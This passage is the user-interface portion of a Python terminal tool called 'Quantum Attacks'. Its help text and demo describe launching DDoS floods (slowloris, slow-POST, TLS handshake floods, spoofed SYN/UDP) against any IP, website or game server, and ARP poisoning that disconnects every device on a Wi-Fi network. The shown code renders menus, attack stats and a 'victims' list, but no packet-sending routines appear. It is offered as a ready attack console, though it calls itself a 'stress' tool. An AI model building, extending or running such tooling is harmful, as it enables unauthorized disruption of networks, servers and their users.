            num = R + "%02d" % i + RST
        else:
            bar = DIM + "░" * bw + RST
            stat = DIM + "· · ·" + RST
            num = DIM + "%02d" % i + RST
        L.append(center("  %s %s  %s  %s" % (num, (W if i <= stage else DIM) + nm.ljust(20) + RST, bar, stat), width))

    L.append("")
    stats = st.get("stats", {}) or {}
    pk = int(stats.get("packets", 0) or 0)
    rq = int(stats.get("requests", 0) or 0)
    cn = int(stats.get("conns", 0) or 0)
    pps = int(stats.get("pps", 0) or 0)
    peak = int(stats.get("peak", 0) or 0)
    el = int(st.get("elapsed", 0) or 0)
    rem = int(st.get("remaining", 0) or 0)

    # everything important sits in one centered block so the screen is symmetric
    blk = []
    blk.append(DIM + "PKT " + RST + Y + ("%8s" % format(pk, ",")) + RST +
             "  " + DIM + "REQ " + RST + Y + ("%8s" % format(rq, ",")) + RST +
             "  " + DIM + "CONN " + RST + W + ("%5s" % format(cn, ",")) + RST +
             "  " + DIM + "PPS " + RST + R + ("%7s" % format(pps, ",")) + RST +
             "  " + DIM + "PEAK " + RST + Y + ("%7s" % format(peak, ",")) + RST)
    tim = (DIM + "T+ " + RST + W + ("%02d:%02d" % (el // 60, el % 60)) + RST)
    if dur:
        c = R if rem <= 10 else W
        tim += ("   " + DIM + "LEFT " + RST + c + ("%02d:%02d" % (rem // 60, rem % 60)) + RST)
    else:
        tim += ("   " + DIM + "LEFT ∞" + RST)
    blk.append(tim)

    hist = list(app.pps_hist[-44:])
    if hist:
        mx = max(hist) or 1
        row = "".join(SPARK[min(7, int(v / mx * 7.999))] for v in hist)
        blk.append(DIM + "RATE " + RST + Y + row + RST)
    else:
        blk.append(DIM + "RATE " + RST + DIM + "…" + RST)

    vd = st.get("victims_detail") or []
    if app.kind == "wifi" and vd:
        parts = []
        for d in vd[:10]:
            t = d["ip"]
            if d.get("name"):
                t += " " + d["name"]
            parts.append(t)
        txt = "  ·  ".join(parts)
        maxw = max(10, min(width - 12, 86))
        if len(txt) > maxw:
            txt = txt[:maxw - 1] + "…"
        blk.append(DIM + "HOSTS " + RST + W + txt + RST)

    pre = " " * max(2, (width - max(vlen(x) for x in blk)) // 2)
    for x in blk:
        L.append(pre + x)

    L.append("")
    logs = list(st.get("log", []))[-6:]
    if logs:
        maxlog = max(20, min(width - 8, 88))
        logrows = []
        for ln in logs:
            if len(ln) > maxlog:
                ln = ln[:maxlog - 1] + "…"
            logrows.append(DIM + "› " + RST + W + ln + RST)
        pre2 = " " * max(2, (width - max(vlen(x) for x in logrows)) // 2)
        for x in logrows:
            L.append(pre2 + x)
    else:
        L.append(center(DIM + "› arming…" + RST, width))

    L.append("")
    stop = "[ BackSpace to Stop the %s Attack ]" % atk
    L.append(center(REV_R + " " + stop + " " + RST, width))
    if app.message and time.time() < app.msg_until:
        L.append("")
        L.append(center(R + app.message + RST, width))
    return L


def render_help(width):
    L = [""]
    L.append("  " + R + B + "Q U A N T U M   A T T A C K S" + RST + DIM + "   ·   keys & features" + RST)
    L.append("  " + GREEN + B + "MADE BY AAYUSH" + RST)
    L.append("  " + DIM + "─" * max(10, width - 4) + RST)
    rows = [
        ("↑ ↓", "change the answer on a question · move between steps on input / scan"),
        ("← →", "also change the answer on a question"),
        ("ENTER", "confirm answer & show next question · edit address · run scan · launch"),
        ("ESC", "back one step · exit from the first question · emergency stop while attacking"),
        ("R", "re-detect the network · in profile view: rescan segment devices"),
        ("BACKSPACE", "clear the address · stop a running attack (restores the network)"),
        ("?", "this help"),
    ]
    for k, d in rows:
        L.append("  " + Y + k.ljust(10) + RST + "  " + W + d + RST)
    L.append("")
    L.append("  " + DIM + "─" * max(10, width - 4) + RST)
    L.append("  " + Y + "ADVANCED" + RST)
    feats = [
        "one-question-at-a-time wizard: TARGET → MODE → PROTOCOL → INTENSITY → DURATION → …",
        "  each answered question disappears and the next one takes its place",
        "auto-detect every launch: connected SSID, gateway IPv4/IPv6, gateway name",
        "TARGET classes: Wi-Fi · Website · Other (any IP)",
        "  Other (any IP) floods any IPv4/IPv6 address - server, game server, VPS, any device",
        "  Other skips the port question and hits every common service + game port",
        "Website ADDRESS is a dropdown: IP Address / Link",
        "  IP Address — ip or hostname (DNS resolved, protocol family set)",
        "  Link — paste any URL, its host is extracted + resolved to an ip automatically",
        "Scan Locally — Wi-Fi: every visible/weak/hidden SSID with BSSID, band, channel, radio, cipher",
        "Scan Locally — Website: full deep scan of the segment",
        "deep device scan: ARP sweep · reverse DNS / NetBIOS · MAC vendor · IPv6 neighbours",
        "  · TCP probe of 20 common ports · SSDP/UPnP friendly name & model",
        "ENTER on any scan result opens its profile: Wi-Fi shows segment devices; host shows its dossier",
        "INTENSITY Low/Medium/High/Insane · DURATION 30s–5m auto-stop · PORT for Website",
        "Website DDoS vectors: HTTP/1.1 pipelined keep-alive · cache-busting paths/UA ·",
        "  slowloris headers · slow-POST RUDY · real TLS handshake + pipelined requests ·",
        "  TLS ClientHello aborted flood · slow-TLS handshake drip · raw spoofed SYN (Npcap)",
        "  raw spoofed UDP (random src IP, dport, payload) · Other hits all ports at once",
        "  HTTP vectors run on plaintext ports, TLS vectors on 443/8443 (HTTPS-only sites",
        "  get full TLS pressure instead of wasted plaintext)",
        "continuous neighbour poisoning during DISCONNECT ALL (re-sent every ~120–220 ms)",
        "live PPS meter, peak, sparkline, reverse-named host list, T+ / LEFT",
    ]
    for f in feats:
        L.append("  " + DIM + "› " + RST + W + f + RST)
    L.append("")
    L.append("  " + DIM + "any key closes" + RST)
    return L


def draw(app):
    cols, rows = shutil.get_terminal_size((100, 34))
    width = max(60, min(cols - 1, 104))

    if app.help:
        lines = render_help(width)
    elif app.running:
        lines = render_ops(app, width)
    elif app.detail:
        lines = render_detail(app, width, max_dev=max(3, min(10, rows - 19)))
    else:
        lines = render_setup(app, width)

    buf = "\x1b[H"
    for ln in lines:
        buf += ln + "\x1b[K\r\n"
    buf += "\x1b[J"

    if app.help:
        hint = "  " + DIM + "any key to close help" + RST
    elif app.running:
        hint = "  " + DIM + "BACKSPACE stop attack   ·   ESC emergency stop" + RST
    elif app.detail:
        hint = "  " + DIM + ("ENTER start attack   ·   ESC back   ·   R rescan" if app.kind == "wifi"
                             else "ENTER start attack   ·   ESC back") + RST
    elif app.scan_state == "scanning":
        hint = "  " + DIM + "scanning… ESC cancel" + RST
    else:
        if app.focus in OPTS:
            hint = "  " + DIM + "↑ ↓ change   ·   ENTER confirm   ·   ESC back   ·   R re-detect   ·   ? help" + RST
        elif app.focus == "address":
            hint = "  " + DIM + "ENTER edit   ·   ↑ ↓ steps   ·   R re-detect   ·   ? help" + RST
        elif app.focus == "scan":
            hint = "  " + DIM + "ENTER run scan   ·   ↑ ↓ steps   ·   ESC back   ·   ? help" + RST
        else:
            hint = "  " + DIM + "ENTER launch   ·   ↑ ↓ steps   ·   ESC back   ·   ? help" + RST
        hint = center(hint, cols)
    buf += "\x1b[%d;1H" % (rows - 1) + hint
    if app.running:
        em = (REV_R + "  ■ EMERGENCY STOP  " + RST +
              " " + R + "kill attack · restore network · ESC" + RST)
    else:
        em = (REV_R + "  ■ EMERGENCY STOP  " + RST +
              " " + DIM + "kill attack · restore network · ESC" + RST)
    buf += "\x1b[%d;1H" % rows + em

    sys.stdout.write(buf)
    sys.stdout.flush()


# ── demo / main ──────────────────────────────────────────────────────────────
def _demo_net():
    return {"ok": True, "ssid": "Home_Network", "gateway": "10.0.0.1",
            "gateway_v6": "fe80::0201:02ff:fe03:0405", "gateway_v6_global": None,
            "subnet": "10.0.0.0/24", "name": "router",
            "wifi": {"state": "connected", "ssid": "Home_Network", "band": "5 GHz",
                     "channel": "36", "auth": "WPA2-Personal", "cipher": "CCMP",
                     "radio": "802.11ac", "signal": "78%", "rx": "780", "tx": "780"}}


def _demo_devices():
    return [
        {"ip": "10.0.0.1", "mac": "02:11:22:33:44:55", "vendor": "", "name": "router",
         "model": "", "ipv6": [], "ports": [53, 80, 443], "label": "Gateway"},
        {"ip": "10.0.0.12", "mac": "aa:bb:cc:dd:ee:01", "vendor": "randomised", "name": "laptop",
         "model": "", "ipv6": [], "ports": [139, 445, 5357], "label": "LAN Host"},
        {"ip": "10.0.0.23", "mac": "aa:bb:cc:dd:ee:02", "vendor": "randomised", "name": "",
         "model": "Smart TV", "ipv6": ["fe80::a8bb:ccff:fedd:ee02"], "ports": [80, 8000, 9100],
         "label": "LAN Host"},
        {"ip": "10.0.0.31", "mac": "b8:27:eb:01:02:03", "vendor": "Raspberry Pi", "name": "pi-hole",
         "model": "", "ipv6": [], "ports": [22, 53, 80], "label": "LAN Host"},
    ]


def demo():
    app = App()
    app.net_state = "ready"
    app.net = _demo_net()
    app.ip = "10.0.0.1"
    app.ip_auto = True
    app.kind = "wifi"
    app.dev_state = "ready"
    app.devices = _demo_devices()
    app.gw_ip = "10.0.0.1"
    app.dev_prefix = "10.0.0.0/24"
    app.detail_item = {"name": "Home_Network", "signal": 78, "auth": "WPA2-Personal",
                       "encryption": "CCMP", "hidden": False,
                       "bssids": [{"bssid": "02:11:22:33:44:55", "signal": 78, "band": "5 GHz",
                                   "channel": 36, "radio": "802.11ac"}]}
    app.sel = "Home_Network"
    app.scan_state = "picked"
    width = 96

    print("=" * 20, "SETUP", "=" * 20)
    print("\n".join(ANSI_RE.sub("", x) for x in render_setup(app, width)))

    app.detail = True
    print("=" * 20, "WIFI PROFILE", "=" * 20)
    print("\n".join(ANSI_RE.sub("", x) for x in render_detail(app, width)))
    app.detail = False

    app._set_value("kind", "website")
    app.detail_item = _demo_devices()[3]
    app.ip = "10.0.0.31"
    app.detail = True
    print("=" * 20, "HOST PROFILE", "=" * 20)
    print("\n".join(ANSI_RE.sub("", x) for x in render_detail(app, width)))
    app.detail = False

    # website setup — Link address type (link already resolved to an IP)
    app.detail_item = None
    app.addr_type = "link"
    app.link_text = "https://example.com/login"
    app.link_host = "example.com"
    app.link_ip = "93.184.216.34"
    app.ip = "93.184.216.34"
    app.ip_text = ""
    app.family = "ipv4"
    print("=" * 20, "WEBSITE · LINK", "=" * 20)
    print("\n".join(ANSI_RE.sub("", x) for x in render_setup(app, width)))
    app.addr_type = "ip"
    app.link_text = ""
    app.link_host = ""
    app.link_ip = ""

    # "Other (any IP)" - arbitrary target: Mode -> Protocol -> IP -> launch
    app._set_value("kind", "other")
    app.family = "ipv4"
    app.ip = ""
    app.ip_text = ""
    app.ip_host = ""
    app.focus = "address"
    print("=" * 20, "OTHER - ANY IP", "=" * 20)
    print("\n".join(ANSI_RE.sub("", x) for x in render_setup(app, width)))
    app.ip = "203.0.113.50"
    app.ip_text = app.ip
    app.ip_host = "game.example.net"
    app.focus = "start"
    print("=" * 20, "OTHER - CONFIRM", "=" * 20)
    print("\n".join(ANSI_RE.sub("", x) for x in render_setup(app, width)))
    app.ip_host = ""
    app.focus = "kind"

    app._set_value("kind", "wifi")
    app.running = True
    app.attack = "ddos"
    app.family = "ipv4"
    app.intensity = "high"
    app.duration = "60"
    app.ssid_used = "Home_Network"
    app.target_used = "10.0.0.1"
    app.pps_hist = [12, 30, 48, 80, 140, 210, 190, 240, 260, 230, 280, 300, 290, 310]
    app.status = {"stage": 2, "elapsed": 12, "remaining": 48, "duration": 60,
                  "intensity": "high", "port": 0,
                  "stats": {"packets": 148, "requests": 0, "pps": 310, "peak": 340},
                  "victims_detail": [{"ip": "10.0.0.12", "name": "laptop"},
                                     {"ip": "10.0.0.31", "name": "pi-hole"}],
                  "log": ["21:36:13  connected devices — sweeping segment",
                          "21:36:16  segment sweep: 5 hosts found",
                          "21:36:18  disconnect all — poisoning neighbour tables",
                          "21:36:18  address resolution hijacked"]}
    print("=" * 20, "OPS", "=" * 20)
    print("\n".join(ANSI_RE.sub("", x) for x in render_ops(app, width)))


def main():
    if "--demo" in sys.argv:
        demo()
        return
    if "-h" in sys.argv or "--help" in sys.argv:
        print("\n".join(make_banner("QUANTUM")))
        print("  A T T A C K S   ·   local stress console   ·   v2.1")
        print("  usage: python QuantumAttacks.py\n")
        print("  ↑↓  move between fields / options     ENTER  open dropdown / profile / start")
        print("  ←→  cycle a field value               R  re-detect network")
        print("  BACKSPACE  stop a running attack      ?  help")
        print("  ESC  emergency stop while running, exit when idle\n")
        return

    enable_vt()
    app = App()
    app.begin_detect()

    sys.stdout.write("\x1b[?1049h\x1b[?25l\x1b[2J\x1b[H")
    sys.stdout.flush()
    try:
        while True:
            app.tick()
            draw(app)
            key = wait_key(90 if (app.running or app.scan_state == "scanning"
                                  or app.dev_state == "probing") else 130)
            if key is None:
                continue
            if key == "none":
                continue
            if not app.on_key(key):
                break
    except KeyboardInterrupt:
        app.emergency()
    finally:
        try:
            app.shutdown()
        finally:
            if not IS_WIN and "_posix_tty_restore" in globals():
                _posix_tty_restore()
            sys.stdout.write("\x1b[?25h\x1b[?1049l\x1b[0m")
            sys.stdout.flush()


if __name__ == "__main__":
    main()
